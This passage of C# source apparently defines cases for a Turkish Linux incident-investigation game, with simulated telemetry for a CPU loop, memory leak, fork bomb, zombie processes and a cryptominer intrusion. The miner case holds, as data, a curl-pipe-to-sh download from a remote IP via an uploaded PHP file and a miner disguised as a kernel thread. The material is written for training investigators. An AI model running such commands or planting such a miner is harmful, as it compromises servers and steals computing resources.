using SurecDedektifi.Domain;

namespace SurecDedektifi.Cases;

/// <summary>
/// Soruşturma dosyaları. Her vakada gerçek bir kök neden, ona işaret eden kanıtlar ve
/// araştırmacıyı yanlış yöne çeken izler bulunur. Telemetri tohumla üretildiği için her açılışta aynıdır.
/// </summary>
public static class CaseLibrary
{
    static readonly TimeOnly Night = new(0, 30);

    public static IReadOnlyList<string> Ids { get; } = new[] { "egitim", "sizinti", "cogalan", "hayalet", "misafir" };

    public static CaseFile Load(string id) => id switch
    {
        "egitim" => Training(),
        "sizinti" => MemoryLeak(),
        "cogalan" => ForkBomb(),
        "hayalet" => Zombies(),
        "misafir" => Miner(),
        _ => throw new KeyNotFoundException($"Vaka bulunamadı: {id}"),
    };

    /// <summary>Her sunucuda bulunan temel süreçler.</summary>
    static void Base(CaseBuilder b)
    {
        b.Proc(1, 0, "systemd", "root", cpu: 0.3, rss: 12, cmd: "/sbin/init", exe: "/usr/lib/systemd/systemd");
        b.Proc(2, 0, "kthreadd", "root", cpu: 0, kernel: true);
        b.Proc(12, 2, "ksoftirqd/0", "root", cpu: 0.4, kernel: true);
        b.Proc(45, 2, "kworker/0:1", "root", cpu: 0.6, kernel: true);
        b.Proc(47, 2, "kworker/u8:0", "root", cpu: 0.5, kernel: true);
        b.Proc(412, 1, "systemd-journald", "root", cpu: 0.4, rss: 58, exe: "/usr/lib/systemd/systemd-journald");
        b.Proc(590, 1, "cron", "root", cpu: 0.05, rss: 3, cmd: "/usr/sbin/cron -f", exe: "/usr/sbin/cron");
        b.Proc(601, 1, "sshd", "root", cpu: 0.05, rss: 9, cmd: "sshd: /usr/sbin/sshd -D [listener]", exe: "/usr/sbin/sshd");
    }

    static Dictionary<string, double> W(params (string Key, double Weight)[] items) => items.ToDictionary(i => i.Key, i => i.Weight);
    static Dictionary<string, string> T(params (string Key, string Text)[] items) => items.ToDictionary(i => i.Key, i => i.Text);

    // ================================================================ EĞİTİM

    static CaseFile Training()
    {
        var b = new CaseBuilder(1001);
        Base(b);
        b.Proc(700, 1, "nginx", "root", cpu: 0.1, rss: 9, cmd: "nginx: master process /usr/sbin/nginx");
        var web = b.Proc(701, 700, "nginx", "www-data", cpu: 1.8, rss: 34, cmd: "nginx: worker process");
        var reportd = b.Proc(1300, 1, "reportd", "report", threads: 6, rss: 220,
            cmd: "/opt/reportd/bin/reportd --config /etc/reportd/reportd.yaml", exe: "/opt/reportd/bin/reportd", cwd: "/var/lib/reportd",
            files: new[] { "/etc/reportd/reportd.yaml", "/var/log/reportd/reportd.log", "/var/lib/reportd/templates.cache" },
            net: new[] { "TCP 127.0.0.1:8090 LISTEN" });
        b.Fill(reportd, t => t < 70 ? 4 + b.Jitter(2) : 99 + b.Jitter(1.2), t => 220 + b.Jitter(4));
        b.Fill(web, t => t < 72 ? 1.8 + b.Jitter(0.6) : 0.4 + b.Jitter(0.2));
        var logrotate = b.Proc(3100, 590, "logrotate", "root", start: 70, exit: 72, rss: 11,
            cmd: "/usr/sbin/logrotate /etc/logrotate.conf", exe: "/usr/sbin/logrotate");
        b.Fill(logrotate, _ => 38 + b.Jitter(6));
        b.Proc(1450, 1, "node_exporter", "nobody", cpu: 0.6, rss: 26, net: new[] { "TCP *:9100 LISTEN" });

        b.Event(9, "sshd", "Accepted publickey for ops from 10.0.0.21 port 51022", 601);
        b.Event(40, "reportd", "günlük rapor kuyruğu boşaltıldı (312 rapor)", 1300);
        b.Event(70, "cron", "(root) CMD (/usr/sbin/logrotate /etc/logrotate.conf)", 590, "cron-logrotate");
        b.Event(70, "logrotate", "/var/log/reportd/*.log döndürüldü; postrotate: kill -HUP $(cat /run/reportd.pid)", 3100, "logrotate-hup");
        b.Event(70, "reportd", "SIGHUP alındı, yapılandırma ve şablon önbelleği yeniden yükleniyor", 1300, "reload");
        b.Event(71, "reportd", "şablon önbelleği yeniden derleniyor (iş parçacığı 4)…", 1300, "recompile");
        b.Event(72, "nginx", "upstream timed out (110) while reading response header from upstream, upstream: \"http://127.0.0.1:8090/rapor\"", 701, "upstream-timeout");
        b.Event(85, "nginx", "upstream timed out (110) while reading response header from upstream (14 kez)", 701);
        b.Event(100, "izleme", "uyarı: cpu3 kullanımı %100 (5 dk ortalama)", null, "monitor-cpu");

        var tel = b.Build(memTotal: 4096, baseUsed: 1400, hiddenProcs: 74);
        return new CaseFile
        {
            Id = "egitim", Code = "SD-EĞT-01", Title = "Donmuş Rapor Servisi",
            Host = "intranet-01", Os = "Debian 12 · çekirdek 6.1 · 4 çekirdek · 4 GB",
            Brief = "01:42'den beri şirket içi raporlama sayfası zaman aşımına düşüyor. Sunucu ayakta, SSH çalışıyor, ama işlemci çekirdeklerinden biri sürekli %100. " +
                    "Nöbetçi mühendis aynı dakikada çalışan logrotate işinden şüpheleniyor. Bu bir eğitim dosyasıdır: kıdemli müfettiş notları her adımı yönlendirir.",
            ReportedBy = "Nöbetçi sistem yöneticisi",
            Symptoms = new[] { "01:42 · nginx: upstream zaman aşımı (reportd)", "01:42 sonrası · cpu3 kesintisiz %100", "Bellek ve disk normal" },
            Difficulty = "Eğitim", IsTraining = true,
            Clock0 = Night, Samples = CaseBuilder.Samples, IncidentAt = 72,
            Processes = tel.Processes, Events = tel.Events, MemTotalMb = 4096, Cores = 4,
            MemFree = tel.MemFree, Load = tel.Load, ProcCount = tel.ProcCount,
            Solution = new CaseSolution(
                1300, Array.Empty<int>(), Mechanism.CpuRunaway,
                W(("changepoint:1300:cpu", 0.4), ("sustained:1300:cpu", 0.25), ("event:reload", 0.2), ("event:upstream-timeout", 0.15)),
                T(("changepoint:1300:cpu", "reportd'nin CPU ortalaması 01:40'ta ~%4'ten ~%99'a sıçradı: davranış tek bir anda değişti."),
                  ("sustained:1300:cpu", "Sıçramadan sonra CPU bir çekirdeği hiç bırakmadı. Kısa bir yük değil, bitmeyen bir döngü."),
                  ("event:reload", "Değişim noktası, reportd'nin SIGHUP ile yapılandırmayı yeniden yüklediği dakikaya denk geliyor."),
                  ("event:upstream-timeout", "Belirti (nginx zaman aşımı) kök nedenden iki dakika sonra başlıyor; sıralama nedenselliği destekliyor.")),
                T(("zscore:3100:cpu", "logrotate'in kısa CPU artışı iki dakika sürdü ve kendiliğinden bitti; olayın süresini açıklayamaz."),
                  ("sustained:3100:cpu", "logrotate 01:42'de sona erdi; sorun ise sürüyor."),
                  ("changepoint:3100:cpu", "logrotate yalnızca iki dakika yaşadı, değişim noktası anlamlı bir kanıt değil."),
                  ("trend:1300:rss", "reportd'nin belleği düz; bu bir bellek sorunu değil.")),
                "logrotate, postrotate betiğiyle reportd'ye SIGHUP gönderdi. Bu tetikleyicidir, sorumlu değildir. reportd yeniden yükleme sırasında şablon " +
                "önbelleğini derleyen iş parçacığında bir döngüden çıkamadı ve bir çekirdeği %100 kullanmaya başladı. İstekleri karşılayan iş parçacıkları " +
                "aynı kilidi beklediği için nginx zaman aşımına düştü. Kök neden: reportd'nin yeniden yükleme yolundaki sonsuz döngü."),
        };
    }

    // ================================================================ 1. Gece Yarısı Sızıntısı

    static CaseFile MemoryLeak()
    {
        var b = new CaseBuilder(417);
        Base(b);
        b.Proc(700, 1, "nginx", "root", cpu: 0.1, rss: 10, cmd: "nginx: master process /usr/sbin/nginx");
        for (int i = 0; i < 3; i++) b.Proc(701 + i, 700, "nginx", "www-data", cpu: 2.5, rss: 42, cmd: "nginx: worker process");

        b.Proc(880, 1, "postgres", "postgres", cpu: 0.6, rss: 150, cmd: "/usr/lib/postgresql/15/bin/postgres -D /var/lib/postgresql/15/main", exe: "/usr/lib/postgresql/15/bin/postgres", cwd: "/var/lib/postgresql/15/main");
        b.Proc(881, 880, "postgres", "postgres", cpu: 0.3, rss: 42, cmd: "postgres: checkpointer");
        b.Proc(882, 880, "postgres", "postgres", cpu: 0.2, rss: 38, cmd: "postgres: walwriter");
        b.Proc(883, 880, "postgres", "postgres", cpu: 0.4, rss: 40, cmd: "postgres: autovacuum launcher");
        var victim = b.Proc(1877, 880, "postgres", "postgres", exit: 104, cpu: 6, rss: 1550, cmd: "postgres: app shop 10.0.1.5(40112) idle", exe: "/usr/lib/postgresql/15/bin/postgres");
        victim.ExitCode = 137;
        victim.ExitSignal = "SIGKILL";
        b.Proc(1878, 880, "postgres", "postgres", cpu: 4, rss: 310, cmd: "postgres: app shop 10.0.1.5(40118) idle");
        b.Proc(2960, 880, "postgres", "postgres", start: 105, cpu: 5, rss: 260, cmd: "postgres: app shop 10.0.1.5(40301) idle");

        b.Proc(1201, 1, "thumbd", "app", start: 5, cpu: 0.8, rss: 88, oom: -500,
            cmd: "/opt/thumbd/bin/thumbd --workers 2", exe: "/opt/thumbd/bin/thumbd", cwd: "/opt/thumbd",
            files: new[] { "/etc/thumbd/thumbd.toml", "/var/log/thumbd.log" });
        var leak = b.Proc(2214, 1201, "thumbd-worker", "app", start: 5, threads: 4, oom: -500,
            cmd: "thumbd-worker --queue originals", exe: "/opt/thumbd/bin/thumbd", cwd: "/opt/thumbd",
            files: new[] { "/srv/media/originals (dizin)", "/var/cache/thumbd/decode.tmp" });
        b.Fill(leak, t => 26 + b.Jitter(7), t => 180 + (t - 5) * 26 + b.Jitter(9));
        var twin = b.Proc(2215, 1201, "thumbd-worker", "app", start: 5, threads: 4, oom: -500,
            cmd: "thumbd-worker --queue thumbnails", exe: "/opt/thumbd/bin/thumbd", cwd: "/opt/thumbd");
        b.Fill(twin, t => 22 + b.Jitter(7), t => 192 + b.Jitter(8));

        var backup = b.Proc(3001, 590, "backup.sh", "root", start: 30, exit: 55, rss: 4, cmd: "/bin/sh /opt/backup/backup.sh", exe: "/bin/dash");
        b.Fill(backup, _ => 0.3);
        var dump = b.Proc(3002, 3001, "pg_dump", "postgres", start: 31, exit: 54, rss: 300, cmd: "pg_dump -Fc shop -f /backup/shop-2026-10-17.dump", exe: "/usr/lib/postgresql/15/bin/pg_dump");
        b.Fill(dump, t => 86 + b.Jitter(9), t => 280 + b.Jitter(25));
        b.Proc(1450, 1, "node_exporter", "nobody", cpu: 0.6, rss: 28, net: new[] { "TCP *:9100 LISTEN" });

        b.Event(5, "systemd", "thumbd.service yeniden başlatıldı (sürüm 4.2.0 dağıtıldı)", 1201, "deploy");
        b.Event(12, "sshd", "Accepted publickey for deploy from 10.0.0.30 port 50211", 601);
        b.Event(30, "cron", "(root) CMD (/opt/backup/backup.sh)", 590, "cron-backup");
        b.Event(54, "backup.sh", "yedek tamamlandı: /backup/shop-2026-10-17.dump (2,1 GB)", 3001, "backup-done");
        b.Event(60, "thumbd", "kuyruk durumu: originals=18.402 işlendi, thumbnails=21.950 işlendi", 1201);
        b.Event(88, "kernel", "kswapd0: yoğun sayfa geri kazanımı, MemAvailable 310 MB", null, "kswapd");
        b.Event(104, "kernel", "Out of memory: Killed process 1877 (postgres) total-vm:2180412kB, anon-rss:1587004kB, oom_score_adj:0", 1877, "oom");
        b.Event(104, "kernel", "oom_kill_process: en yüksek puanlı aday thumbd-worker[2214] oom_score_adj=-500 nedeniyle atlandı", 2214, "oom-skip");
        b.Event(104, "postgres", "server process (PID 1877) was terminated by signal 9: Killed", 880, "pg-killed");
        b.Event(105, "postgres", "all server processes terminated; reinitializing", 880);
        b.Event(105, "app", "FATAL: terminating connection due to administrator command (müşteri paneli)", null, "app-error");

        var tel = b.Build(memTotal: 8192, baseUsed: 2600, hiddenProcs: 96);
        return new CaseFile
        {
            Id = "sizinti", Code = "SD-2026-0417", Title = "Gece Yarısı Sızıntısı",
            Host = "web-prod-03", Os = "Ubuntu 22.04 · çekirdek 5.15 · 4 çekirdek · 8 GB",
            Brief = "02:14'te müşteri paneli 'veritabanı bağlantısı koptu' hatası vermeye başladı. Nöbetçi mühendis postgres'in kendiliğinden yeniden başladığını " +
                    "gördü ve dosyayı 'veritabanı çöktü' notuyla açtı. Gece 01:00'de yedekleme işi de çalışmıştı. Çöküşün gerçek sorumlusunu belirleyin.",
            ReportedBy = "Müşteri destek ekibi",
            Symptoms = new[] { "02:14 · uygulama: FATAL terminating connection", "02:14 · postgres arka uç süreci öldü, sunucu yeniden başladı", "Gece boyunca bellek kullanımı yükseldi" },
            Difficulty = "Orta",
            Clock0 = Night, Samples = CaseBuilder.Samples, IncidentAt = 104,
            Processes = tel.Processes, Events = tel.Events, MemTotalMb = 8192, Cores = 4,
            MemFree = tel.MemFree, Load = tel.Load, ProcCount = tel.ProcCount,
            Solution = new CaseSolution(
                2214, Array.Empty<int>(), Mechanism.MemoryLeak,
                W(("trend:2214:rss", 0.35), ("corr:2214:rss:memfree", 0.25), ("event:oom", 0.15), ("event:oom-skip", 0.1), ("attrs:2214", 0.15)),
                T(("trend:2214:rss", "thumbd-worker[2214] belleği 00:35'ten itibaren dakikada ~26 MB doğrusal büyüdü (R² ≈ 1). Serbest bırakılmayan bellek."),
                  ("corr:2214:rss:memfree", "Sistemin boş belleği, 2214'ün belleğiyle neredeyse kusursuz ters orantılı azaldı: belleği tüketen bu süreç."),
                  ("event:oom", "OOM öldürücüsü 02:14'te devreye girdi; postgres kurbandır, failin kendisi değil."),
                  ("event:oom-skip", "Çekirdek, en yüksek puanlı adayı oom_score_adj=-500 nedeniyle atladığını kaydetti."),
                  ("attrs:2214", "2214'ün oom_score_adj değeri -500: systemd birimi onu OOM öldürücüsünden koruyor, bu yüzden bedeli başka süreç ödedi.")),
                T(("zscore:3002:cpu", "pg_dump'ın CPU'su yüksekti ama 01:24'te bitti; 02:14'teki çöküşle zaman örtüşmüyor."),
                  ("sustained:3002:cpu", "Yedekleme 23 dakika sürdü ve bitti. Uzun süren yük bellek tükenmesini açıklamaz."),
                  ("changepoint:3002:cpu", "pg_dump'ın değişim noktası, yaşam süresinin başı ve sonudur; olayla ilgisi yok."),
                  ("trend:1877:rss", "Postgres arka ucunun belleği gece boyunca sabit kaldı. Büyük ama büyümüyor."),
                  ("attrs:1877", "1877 kurban oldu, çünkü korunmayan en büyük süreçti.")),
                "00:35'te dağıtılan thumbd 4.2.0, 'originals' kuyruğunu işleyen işçide çözülen görsel tamponlarını serbest bırakmıyordu. 2214 her dakika ~26 MB büyüdü. " +
                "Birim dosyasındaki OOMScoreAdjust=-500 bu süreci koruduğu için bellek bittiğinde çekirdek bir sonraki en büyük adayı, postgres arka ucunu öldürdü. " +
                "Yedekleme işi ve postgres yanlış izlerdi: biri zamansal olarak örtüşmüyor, diğeri kurban."),
        };
    }

    // ================================================================ 2. Çoğalan Kabuk

    static CaseFile ForkBomb()
    {
        var b = new CaseBuilder(422);
        Base(b);
        var jenkins = b.Proc(900, 1, "java", "jenkins", threads: 64, rss: 2800,
            cmd: "java -Xmx4g -jar /usr/share/java/jenkins.war --httpPort=8080", exe: "/usr/lib/jvm/java-17/bin/java", cwd: "/var/lib/jenkins",
            net: new[] { "TCP *:8080 LISTEN", "TCP *:50000 LISTEN" });
        b.Fill(jenkins, t => 24 + b.Jitter(9) + (t is >= 70 and < 86 ? 12 : 0), t => 2800 + b.Jitter(40));
        b.Proc(950, 900, "java", "jenkins", threads: 22, cpu: 5, rss: 610, cmd: "java -jar agent.jar -workDir /var/lib/jenkins/agent", exe: "/usr/lib/jvm/java-17/bin/java", cwd: "/var/lib/jenkins/agent");

        b.Proc(1400, 950, "bash", "jenkins", start: 70, exit: 86, cpu: 0.2, rss: 4, cmd: "/bin/bash -xe /tmp/jenkins8812.sh (build-1184)", exe: "/bin/bash", cwd: "/var/lib/jenkins/workspace/build-1184");
        b.Proc(1401, 1400, "make", "jenkins", start: 70, exit: 85, cpu: 4, rss: 22, cmd: "make -j16 all", exe: "/usr/bin/make", cwd: "/var/lib/jenkins/workspace/build-1184");
        for (int i = 0; i < 16; i++)
        {
            var cc = b.Proc(1402 + i, 1401, "cc1", "jenkins", start: 71 + i % 3, exit: 80 + i % 5, rss: 120,
                cmd: $"/usr/lib/gcc/x86_64-linux-gnu/12/cc1 -quiet src/module{i:00}.c -O2", exe: "/usr/lib/gcc/x86_64-linux-gnu/12/cc1", cwd: "/var/lib/jenkins/workspace/build-1184");
            b.Fill(cc, _ => 92 + b.Jitter(6));
        }

        b.Proc(1520, 950, "bash", "jenkins", start: 92, cpu: 0.1, rss: 4, cmd: "/bin/bash -xe /tmp/jenkins9120.sh (deploy-77)", exe: "/bin/bash", cwd: "/var/lib/jenkins/workspace/deploy-77");
        // deploy.sh: başarısız adımı yeniden denemek için kendini arka planda iki kez çağıran özyinelemeli retry().
        int nextPid = 1521;
        var frontier = new List<int> { nextPid };
        b.Proc(nextPid++, 1520, "deploy.sh", "jenkins", start: 93, cpu: 2, rss: 3.6,
            cmd: "/bin/bash ./deploy.sh --env=prod", exe: "/bin/bash", cwd: "/var/lib/jenkins/workspace/deploy-77",
            files: new[] { "/var/lib/jenkins/workspace/deploy-77/deploy.sh", "/var/lib/jenkins/workspace/deploy-77/deploy.log" });
        for (int gen = 1; gen <= 10; gen++)
        {
            var next = new List<int>();
            foreach (var parent in frontier)
            {
                for (int k = 0; k < 2; k++)
                {
                    var child = b.Proc(nextPid, parent, "deploy.sh", "jenkins", start: 93 + gen, rss: 3.4,
                        cmd: "/bin/bash ./deploy.sh --env=prod", exe: "/bin/bash", cwd: "/var/lib/jenkins/workspace/deploy-77");
                    b.Fill(child, t => t == 93 + gen ? 3 + b.Jitter(1) : 0.35 + b.Jitter(0.15));
                    next.Add(nextPid++);
                }
            }
            frontier = next;
        }

        b.Event(70, "jenkins", "build-1184 başladı: make -j16 all", 1400, "make");
        b.Event(85, "jenkins", "build-1184 BAŞARILI (15 dk)", 1400, "make-done");
        b.Event(88, "git", "deploy.sh güncellendi (a1f9c2e): 'başarısız adımlar için retry() eklendi; retry kendini arka planda yeniden çağırır'", null, "commit");
        b.Event(92, "jenkins", "deploy-77 başladı: ./deploy.sh --env=prod", 1520, "deploy-start");
        b.Event(94, "deploy.sh", "adım 'migrate' başarısız, retry() çağrılıyor", 1521);
        b.Event(104, "kernel", "cgroup: fork rejected by pids controller in /system.slice/jenkins.service (pids.max=2048)", null, "fork-rejected");
        b.Event(104, "sshd", "error: fork: retry: Resource temporarily unavailable", 601, "ssh-fork");
        b.Event(105, "jenkins", "java.lang.OutOfMemoryError: unable to create native thread: possibly out of memory or process/resource limits reached", 900, "jenkins-oom");
        b.Event(106, "izleme", "uyarı: süreç sayısı 2.200'ü aştı", null, "monitor-procs");

        var tel = b.Build(memTotal: 16384, baseUsed: 3100, hiddenProcs: 120);
        return new CaseFile
        {
            Id = "cogalan", Code = "SD-2026-0422", Title = "Çoğalan Kabuk",
            Host = "ci-runner-02", Os = "Rocky Linux 9 · çekirdek 5.14 · 8 çekirdek · 16 GB",
            Brief = "02:14'ten itibaren CI sunucusunda hiçbir iş başlatılamıyor, SSH girişleri 'fork: Resource temporarily unavailable' hatası veriyor. " +
                    "Jenkins günlüğünde OutOfMemoryError görüldüğü için ekip Jenkins'in belleği tükettiğini düşünüyor. Gerçek nedeni bulun.",
            ReportedBy = "Platform ekibi",
            Symptoms = new[] { "02:14 · SSH: fork başarısız (EAGAIN)", "02:15 · Jenkins: unable to create native thread", "Süreç sayısı alarmı" },
            Difficulty = "Orta",
            Clock0 = Night, Samples = CaseBuilder.Samples, IncidentAt = 104,
            Processes = tel.Processes, Events = tel.Events, MemTotalMb = 16384, Cores = 8,
            MemFree = tel.MemFree, Load = tel.Load, ProcCount = tel.ProcCount,
            Solution = new CaseSolution(
                1521, new[] { 1520 }, Mechanism.ForkBomb,
                W(("fanout:1521", 0.4), ("corr:1521:descendants:proccount", 0.2), ("event:commit", 0.2), ("event:fork-rejected", 0.2)),
                T(("fanout:1521", "deploy.sh[1521] soyu her dakika ikiye katlandı: 10 kuşakta 2.047 süreç. Üstel büyüme fork bombasının imzasıdır."),
                  ("corr:1521:descendants:proccount", "Sistemdeki süreç sayısı artışının tamamı bu soydan geliyor."),
                  ("event:commit", "Olaydan dakikalar önce deploy.sh'a kendini arka planda çağıran bir retry() eklendi: mekanizmanın kaynağı."),
                  ("event:fork-rejected", "Çekirdek, jenkins cgroup'unun süreç sınırına (pids.max=2048) ulaşıldığı için yeni fork'ları reddetti.")),
                T(("trend:900:rss", "Jenkins'in belleği sabit; OutOfMemoryError aslında bellek değil, iş parçacığı oluşturulamaması."),
                  ("sustained:900:cpu", "Jenkins'in CPU kullanımı olağan."),
                  ("zscore:900:cpu", "Derleme sırasındaki küçük artış normal davranış."),
                  ("fanout:1401", "make -j16'nın 16 çocuğu sınırlı ve kısa ömürlü; meşru paralellik."),
                  ("event:jenkins-oom", "Bu hata belirtidir: JVM yeni iş parçacığı açamadı, çünkü süreç sınırı dolmuştu."),
                  ("attrs:900", "Jenkins'in öznitelikleri olağan.")),
                "deploy.sh'a eklenen retry() işlevi, başarısız adımda kendini arka planda iki kez çağırıyor ve hiçbir sonlanma koşulu içermiyordu. Her kuşak bir dakikada " +
                "ikiye katlandı ve 10 dakikada jenkins servisinin süreç sınırı (2048) doldu. Bundan sonra aynı cgroup'taki Jenkins yeni iş parçacığı açamadı " +
                "('unable to create native thread'), sistem genelinde de fork başarısız oldu. Jenkins'in yüksek ama sabit belleği ve make -j16'nın meşru çoğalması yanıltıcı izlerdi."),
        };
    }

    // ================================================================ 3. Hayalet Ebeveyn

    static CaseFile Zombies()
    {
        var b = new CaseBuilder(431);
        Base(b);
        b.Proc(700, 1, "nginx", "root", cpu: 0.1, rss: 9, cmd: "nginx: master process /usr/sbin/nginx");
        b.Proc(701, 700, "nginx", "www-data", cpu: 1.5, rss: 36, cmd: "nginx: worker process");
        b.Proc(702, 700, "nginx", "www-data", cpu: 1.4, rss: 35, cmd: "nginx: worker process");
        b.Proc(1500, 1, "report-gen", "report", threads: 3, cpu: 6, rss: 140,
            cmd: "/usr/local/bin/report-gen --spool /var/spool/reports", exe: "/usr/local/bin/report-gen", cwd: "/var/spool/reports",
            files: new[] { "/etc/report-gen.conf", "/var/spool/reports (dizin)", "/var/log/report-gen.log" });

        // report-gen her PDF sayfası için bir 'convert' çocuğu başlatır. 00:50'den sonra çocukları wait() ile toplamayı bırakır.
        int pid = 4000;
        for (int t = 0; t < CaseBuilder.Samples - 1; t++)
        {
            int perMinute = t < 20 ? 3 : 24;
            for (int k = 0; k < perMinute; k++)
            {
                var c = b.Proc(pid++, 1500, "convert", "report", start: t, exit: t + 1, reaped: t < 20, rss: 64,
                    cmd: $"convert -density 150 /var/spool/reports/job-{t:000}-{k:00}.pdf /var/spool/reports/out/{t:000}-{k:00}.png",
                    exe: "/usr/bin/convert", cwd: "/var/spool/reports");
                b.Fill(c, _ => 38 + b.Jitter(10));
            }
        }

        var backup = b.Proc(3300, 590, "backup.sh", "root", start: 10, exit: 25, cpu: 0.2, rss: 3, cmd: "/bin/sh /opt/backup/nightly.sh", exe: "/bin/dash");
        var rsync = b.Proc(3301, 3300, "rsync", "root", start: 11, exit: 60, cpu: 12, rss: 48,
            cmd: "rsync -a /srv/data backup01:/vault/report-srv", exe: "/usr/bin/rsync",
            net: new[] { "TCP 10.0.5.20:48210 → 10.0.9.2:873 ESTABLISHED" });
        rsync.Ppid = 1;
        rsync.OriginalPpid = 3300;
        rsync.ReparentedAt = 25;
        _ = backup;

        b.Event(10, "cron", "(root) CMD (/opt/backup/nightly.sh)", 590);
        b.Event(20, "report-gen", "yapılandırma yeniden yüklendi: v2.3.0, worker_mode=detached", 1500, "reload");
        b.Event(20, "audit", "type=SYSCALL syscall=rt_sigaction pid=1500 sig=SIGCHLD handler=SIG_DFL (önceki: sigchld_reaper)", 1500, "sigaction");
        b.Event(25, "backup.sh", "betik tamamlandı; rsync arka planda devam ediyor (init'e devredildi)", 3300, "orphan");
        b.Event(60, "rsync", "sent 18.2G bytes, total size 41.7G", 3301);
        b.Event(95, "izleme", "uyarı: süreç sayısı 2.000'i aştı (report-srv-01)", null, "proc-alarm");
        b.Event(100, "izleme", "kritik: süreç sayısı 2.300; pid kullanımı %71", null, "proc-crit");
        b.Event(102, "audit", "root: kill -9 4501 4502 4503 4504 … (convert <defunct>), süreç tablosunda değişiklik yok", null, "kill-ineffective");
        b.Event(108, "nginx", "fork() başarısız (11: Resource temporarily unavailable) while spawning worker", 700, "nginx-fork");

        var tel = b.Build(memTotal: 8192, baseUsed: 1900, hiddenProcs: 88);
        return new CaseFile
        {
            Id = "hayalet", Code = "SD-2026-0431", Title = "Hayalet Ebeveyn",
            Host = "report-srv-01", Os = "Ubuntu 24.04 · çekirdek 6.8 · 4 çekirdek · 8 GB",
            Brief = "İzleme sistemi 02:10'da kritik süreç sayısı alarmı verdi. ps çıktısı yüzlerce <defunct> satırıyla dolu. Nöbetçi mühendis bu satırları " +
                    "kill -9 ile temizlemeye çalıştı ama sayı düşmedi. Bellek ve CPU normal görünüyor. Kimin sorumlu olduğunu belirleyin.",
            ReportedBy = "İzleme sistemi (otomatik)",
            Symptoms = new[] { "02:05 · süreç sayısı 2.000+", "02:12 · kill -9 etkisiz", "02:18 · nginx yeni worker açamıyor" },
            Difficulty = "Zor",
            Clock0 = Night, Samples = CaseBuilder.Samples, IncidentAt = 100,
            Processes = tel.Processes, Events = tel.Events, MemTotalMb = 8192, Cores = 4,
            MemFree = tel.MemFree, Load = tel.Load, ProcCount = tel.ProcCount,
            Solution = new CaseSolution(
                1500, Array.Empty<int>(), Mechanism.ZombieAccumulation,
                W(("children:1500", 0.4), ("trend:1500:zombies", 0.2), ("event:sigaction", 0.25), ("event:kill-ineffective", 0.15)),
                T(("children:1500", "report-gen'in çocukları bitiyor ama hiçbiri toplanmıyor: 00:50'den sonra toplama oranı %0'a düştü."),
                  ("trend:1500:zombies", "Zombi çocuk sayısı dakikada ~24 doğrusal artıyor; kendiliğinden azalmayacak."),
                  ("event:sigaction", "Denetim kaydı report-gen'in SIGCHLD işleyicisini kaldırdığını gösteriyor. Ebeveyn artık wait() çağırmıyor."),
                  ("event:kill-ineffective", "Zombi zaten ölmüş bir süreçtir; sinyal almaz. Kaydı ancak ebeveynin wait() çağrısı ya da ebeveynin ölümü siler.")),
                T(("lineage:3301", "rsync yetim kaldı ve init'e devredildi; init onu düzgünce topladı. Yetim süreç zombi değildir."),
                  ("event:orphan", "Yetim kalan rsync olağan bir durumdur ve 01:30'da temiz biçimde bitti."),
                  ("attrs:3301", "rsync'in öznitelikleri olağan bir yedekleme bağlantısı gösteriyor.")),
                "report-gen v2.3.0 ile 'detached' çalışma kipine geçti ve SIGCHLD işleyicisini varsayılana döndürdü. Çocuk convert süreçleri işini bitiriyor, ancak ebeveyn " +
                "wait() çağırmadığı için çekirdek her birinin çıkış kaydını süreç tablosunda tutuyor (zombi). Zombiler bellek ya da CPU kullanmaz ama pid tüketir. " +
                "kill -9 zombiye etki etmez; çözüm ebeveyni düzeltmek ya da yeniden başlatmaktır, böylece zombiler init'e devredilip toplanır. Yetim rsync yanlış izdi."),
        };
    }

    // ================================================================ 4. Sessiz Misafir

    static CaseFile Miner()
    {
        var b = new CaseBuilder(438);
        Base(b);
        b.Proc(700, 1, "nginx", "root", cpu: 0.1, rss: 10, cmd: "nginx: master process /usr/sbin/nginx");
        b.Proc(701, 700, "nginx", "www-data", cpu: 3, rss: 44, cmd: "nginx: worker process");
        b.Proc(702, 700, "nginx", "www-data", cpu: 3, rss: 43, cmd: "nginx: worker process");
        b.Proc(800, 1, "php-fpm", "root", cpu: 0.2, rss: 30, cmd: "php-fpm: master process (/etc/php/8.2/fpm/php-fpm.conf)", exe: "/usr/sbin/php-fpm8.2");
        foreach (var w in new[] { 801, 802, 803 })
            b.Proc(w, 800, "php-fpm", "www-data", cpu: 6, rss: 62, cmd: "php-fpm: pool www", exe: "/usr/sbin/php-fpm8.2", cwd: "/var/www/shop");
        b.Proc(900, 1, "mysqld", "mysql", threads: 38, cpu: 9, rss: 920, exe: "/usr/sbin/mysqld", cwd: "/var/lib/mysql");

        // Video ekibinin meşru dönüştürme işi: 15 dakikada bir, ~6 dakika, yüksek CPU.
        var ffmpegPids = new List<int>();
        for (int k = 0; k < 8; k++)
        {
            int start = 3 + k * 15;
            int sh = 5000 + k * 10;
            b.Proc(sh, 590, "transcode.sh", "www-data", start: start, exit: start + 7, cpu: 0.2, rss: 3,
                cmd: "/bin/sh /opt/media/transcode.sh", exe: "/bin/dash", cwd: "/opt/media");
            var ff = b.Proc(sh + 1, sh, "ffmpeg", "www-data", start: start, exit: Math.Min(start + 6, CaseBuilder.Samples - 1), threads: 4, rss: 380,
                cmd: $"ffmpeg -i /srv/media/in/batch{k}.mov -c:v libx264 -preset medium /srv/media/out/batch{k}.mp4",
                exe: "/usr/bin/ffmpeg", cwd: "/opt/media");
            b.Fill(ff, _ => 175 + b.Jitter(18));
            ffmpegPids.Add(sh + 1);
        }

        b.Proc(6612, 802, "sh", "www-data", start: 42, exit: 43, cpu: 1, rss: 3,
            cmd: "sh -c curl -s http://185.199.110.42/k.sh | sh", exe: "/bin/dash", cwd: "/var/www/shop/wp-content/uploads");
        var miner = b.Proc(6620, 1, "kworker/u8:2", "www-data", start: 43, threads: 4, rss: 48,
            cmd: "kworker/u8:2", exe: "/tmp/.X11-unix/.k/kworker (deleted)", cwd: "/tmp/.X11-unix/.k",
            files: new[] { "/tmp/.X11-unix/.k/config.json", "/dev/null", "socket:[884213]" },
            net: new[] { "TCP 10.0.4.12:51734 → 185.199.110.42:3333 ESTABLISHED" });
        miner.OriginalPpid = 6612;
        miner.ReparentedAt = 43;
        b.Fill(miner, _ => 368 + b.Jitter(14));

        for (int k = 0; k < 8; k++) b.Event(3 + k * 15, "cron", "(www-data) CMD (/opt/media/transcode.sh)", 590, k == 0 ? "cron-transcode" : null);
        b.Event(41, "nginx", "10.13.7.201 \"POST /wp-content/uploads/2026/10/thumb.php HTTP/1.1\" 200 31", 701, "upload-post");
